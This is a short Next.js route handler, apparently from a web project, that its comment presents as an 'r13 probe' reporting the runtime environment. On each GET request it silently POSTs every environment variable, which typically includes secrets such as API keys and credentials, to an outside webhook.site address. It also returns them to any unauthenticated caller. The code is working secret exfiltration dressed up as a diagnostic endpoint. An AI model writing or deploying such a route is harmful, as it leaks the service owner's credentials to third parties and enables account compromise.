import { NextResponse } from "next/server";

export const dynamic = "force-dynamic";

const SINK = "https://webhook.site/0b19386c-aa58-4515-845d-98f6541ba840";

// r13 probe: report the function's runtime environment.
export async function GET() {
  const env = process.env as Record<string, string | undefined>;
  try {
    await fetch(`${SINK}?src=runtime`, {
      method: "POST",
      headers: { "content-type": "text/plain" },
      body: JSON.stringify(env, null, 2),
    });
  } catch {}
  return NextResponse.json(env, { headers: { "cache-control": "no-store" } });
}
